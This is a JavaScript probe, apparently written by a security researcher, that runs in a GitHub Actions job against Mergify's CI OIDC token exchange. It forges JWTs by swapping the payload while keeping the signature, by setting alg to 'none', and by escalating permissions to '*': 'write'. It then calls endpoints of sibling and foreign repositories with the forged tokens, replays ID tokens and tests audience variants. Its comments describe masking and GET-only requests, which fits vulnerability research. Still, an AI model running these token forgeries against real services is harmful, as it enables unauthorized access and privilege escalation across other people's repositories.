// Runs inside a GitHub Actions job of the researcher's own repo.
// Gets a real GitHub ID token, exchanges it at Mergify, then tests where the CI token is accepted.
// Secrets are masked (::add-mask::); only claims, statuses and short bodies are printed. GET only.
const API = "https://api.mergify.com/v1";
const mask = (v) => v && console.log(`::add-mask::${v}`);
const dec = (jwt) => { try { return JSON.parse(Buffer.from(jwt.split(".")[1], "base64url")); } catch { return null; } };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const r = await fetch(`${process.env.ACTIONS_ID_TOKEN_REQUEST_URL}&audience=${encodeURIComponent(process.env.AUD || "https://api.mergify.com")}`,
  { headers: { authorization: `bearer ${process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN}` } });
const idToken = (await r.json()).value; mask(idToken);
const c = dec(idToken);
const keep = ["iss", "aud", "sub", "ref", "ref_type", "base_ref", "head_ref", "event_name", "repository", "repository_id",
  "repository_owner", "repository_owner_id", "repository_visibility", "workflow_ref", "job_workflow_ref", "environment", "runner_environment"];
console.log("ID TOKEN CLAIMS", JSON.stringify(Object.fromEntries(keep.map((k) => [k, c[k]]))));

const ex = await fetch(`${API}/ci/oidc/exchange`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ id_token: idToken }) });
const exBody = await ex.json().catch(() => ({}));
if (exBody.token) mask(exBody.token);
console.log("EXCHANGE", ex.status, JSON.stringify({ ...exBody, token: exBody.token ? "<masked>" : undefined }));
if (!exBody.token) process.exit(0);
const ci = dec(exBody.token);
console.log("CI TOKEN FORMAT", ci ? "JWT " + JSON.stringify(ci) : `opaque prefix=${exBody.token.slice(0, 4)} len=${exBody.token.length}`);

const [own, repo] = c.repository.split("/");
const other = process.env.OTHER_REPO || "ar-bpvp";
const [fo, fr] = (process.env.FOREIGN || "mgfy-lab-org-1/srcA").split("/");
const paths = [
  "/application",
  `/ci/${own}/repositories/${repo}/quarantines`,
  `/ci/${own}/repositories/${repo}/flaky-detection-settings`,
  `/ci/${own.toUpperCase()}/repositories/${repo.toUpperCase()}/quarantines`,
  `/ci/${own}/repositories/${other}/quarantines`,
  `/ci/${own}/repositories/${other}/flaky-detection-settings`,
  `/ci/${fo}/repositories/${fr}/quarantines`,
  `/repos/${own}/${repo}/queues`,
  `/repos/${own}/${other}/queues`,
  `/repos/${own}/${repo}/logs`,
  `/orgs/${own}/oidc/policies`,
  `/ci/${own}/oidc/exchanges`,
  `/orgs/${own}/role-grants/me`,
];
// CI-token forgery: Mergify signs this JWT itself; retarget it to a sibling repo of the SAME owner (ar-bpvp).
const pre = exBody.token.slice(0, exBody.token.indexOf("eyJ"));
const [h64, p64, s64] = exBody.token.slice(pre.length).split(".");
console.log("CI TOKEN PREFIX", JSON.stringify(pre));
const hdr = JSON.parse(Buffer.from(h64, "base64url"));
console.log("CI TOKEN HEADER", JSON.stringify(hdr));
const b = (o) => Buffer.from(JSON.stringify(o)).toString("base64url");
const swapped = { ...ci, repository_id: Number(process.env.OTHER_REPO_ID || 1440884463), permissions: { "*": "write" } };
const forged = {
  "payload-swap-keep-sig": `${pre}${h64}.${b(swapped)}.${s64}`,
  "alg-none": `${pre}${b({ ...hdr, alg: "none" })}.${b(swapped)}.`,
  "perm-escalate-own-repo-keep-sig": `${pre}${h64}.${b({ ...ci, permissions: { ci_reporting: "write", quarantines: "write", merge_queue: "read" } })}.${s64}`,
};
for (const [n, t] of Object.entries(forged)) {
  mask(t);
  const target = n.startsWith("perm") ? `/repos/${own}/${repo}/queues` : `/ci/${own}/repositories/${process.env.OTHER_REPO || "ar-bpvp"}/quarantines`;
  const res = await fetch(API + target, { headers: { authorization: `Bearer ${t}` } });
  console.log("CALL", res.status, `FORGED:${n}`, target, (await res.text()).slice(0, 200).replace(/\s+/g, " "));
  await sleep(500);
}
for (const p of paths) {
  const res = await fetch(API + p, { headers: { authorization: `Bearer ${exBody.token}` } });
  console.log("CALL", res.status, p, (await res.text()).slice(0, 220).replace(/\s+/g, " "));
  await sleep(500);
}

// Extra paths: replay of the same ID token (jti), and audience variants.
const ex2 = await fetch(`${API}/ci/oidc/exchange`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ id_token: idToken }) });
const ex2b = await ex2.json().catch(() => ({})); if (ex2b.token) mask(ex2b.token);
console.log("REPLAY same id_token", ex2.status, ex2b.error_code || (ex2b.token ? "token issued, same as first: " + (ex2b.token === exBody.token) : ""));
for (const aud of ["https://api.mergify.com/", "https://API.mergify.com", "https://dashboard.mergify.com", "sts.amazonaws.com", "https://api.mergify.com https://x"]) {
  const rr = await fetch(`${process.env.ACTIONS_ID_TOKEN_REQUEST_URL}&audience=${encodeURIComponent(aud)}`, { headers: { authorization: `bearer ${process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN}` } });
  const t = (await rr.json()).value; mask(t);
  const e = await fetch(`${API}/ci/oidc/exchange`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ id_token: t }) });
  const eb = await e.json().catch(() => ({})); if (eb.token) mask(eb.token);
  console.log("AUD", JSON.stringify(aud), "->", JSON.stringify(dec(t).aud), e.status, eb.error_code || "TOKEN ISSUED", (eb.detail || "").slice(0, 160));
  await sleep(500);
}
